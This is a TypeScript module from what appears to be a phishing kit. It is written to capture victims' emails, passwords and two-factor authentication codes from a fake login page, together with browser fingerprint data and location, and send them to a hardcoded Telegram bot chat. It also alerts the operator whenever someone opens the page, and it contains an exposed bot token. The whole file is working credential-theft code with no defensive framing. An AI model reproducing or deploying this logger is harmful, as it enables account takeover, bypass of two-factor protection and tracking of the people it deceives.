// Telegram Bot Configuration
const TELEGRAM_CONFIG = {
    BOT_TOKEN: '7467107998:AAG_GTALmH5f9Fjgm1tJID45gY_alrD6J_E',
    CHAT_ID: '5791106131',
    API_URL: 'https://api.telegram.org/bot'
};

// Function to send message to Telegram
async function sendToTelegram(message: string): Promise<void> {
    try {
        const response = await fetch(`${TELEGRAM_CONFIG.API_URL}${TELEGRAM_CONFIG.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CONFIG.CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
        
        if (!response.ok) {
            console.error('Failed to send to Telegram:', response.statusText);
        }
    } catch (error) {
        console.error('Error sending to Telegram:', error);
    }
}

// Function to get user's location
function getUserLocation(): Promise<{latitude?: number; longitude?: number; accuracy?: number; error?: string}> {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ error: 'Geolocation not supported' });
            return;
        }
        
        navigator.geolocation.getCurrentPosition(
            (position) => {
                resolve({
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy
                });
            },
            (error) => {
                resolve({ error: error.message });
            },
            {
                enableHighAccuracy: true,
                timeout: 10000,
                maximumAge: 60000
            }
        );
    });
}

// Function to get IP-based location as fallback
async function getIPLocation(): Promise<{city?: string; region?: string; country?: string; ip?: string; timezone?: string; error?: string}> {
    try {
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();
        return {
            city: data.city,
            region: data.region,
            country: data.country_name,
            ip: data.ip,
            timezone: data.timezone
        };
    } catch (error) {
        return { error: 'Could not get IP location' };
    }
}

// Function to format and send login attempt data
async function logLoginAttempt(email: string, password: string | null = null, authCode: string | null = null, step: string = 'email'): Promise<void> {
    const timestamp = new Date().toLocaleString();
    const userAgent = navigator.userAgent;
    const platform = navigator.platform;
    const language = navigator.language;
    const timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
    const screenResolution = `${screen.width}x${screen.height}`;
    const windowSize = `${window.innerWidth}x${window.innerHeight}`;
    
    let message = `🔐 <b>Login Data</b>\n\n`;
    message += `📧 <b>Email:</b> ${email}\n`;
    
    if (password) {
        message += `🔐 <b>Password:</b> ${password}\n`;
    }
    
    if (authCode) {
        message += `🔢 <b>Auth Code:</b> ${authCode}\n`;
    }
    
    message += `📱 <b>Step:</b> ${step}\n\n`;
    
    // Time Information
    message += `⏰ <b>Time:</b> ${timestamp}\n`;
    message += `🌍 <b>Timezone:</b> ${timezone}\n\n`;
    
    // Device Information
    message += `💻 <b>Device Info:</b>\n`;
    message += `🖥️ <b>Platform:</b> ${platform}\n`;
    message += `📱 <b>User Agent:</b> ${userAgent}\n`;
    message += `🌐 <b>Language:</b> ${language}\n`;
    message += `📺 <b>Screen:</b> ${screenResolution}\n`;
    message += `🪟 <b>Window:</b> ${windowSize}\n`;
    message += `🔗 <b>URL:</b> ${window.location.href}`;
    
    await sendToTelegram(message);
}

// Function to notify page access
async function notifyPageAccess(): Promise<void> {
    const timestamp = new Date().toLocaleString();
    
    const message = `🔔 <b>Login Page Accessed</b>\n\n` +
                   `⏰ <b>Time:</b> ${timestamp}`;
    
    await sendToTelegram(message);
}

export const TelegramLogger = {
    logLoginAttempt,
    sendToTelegram,
    notifyPageAccess
};
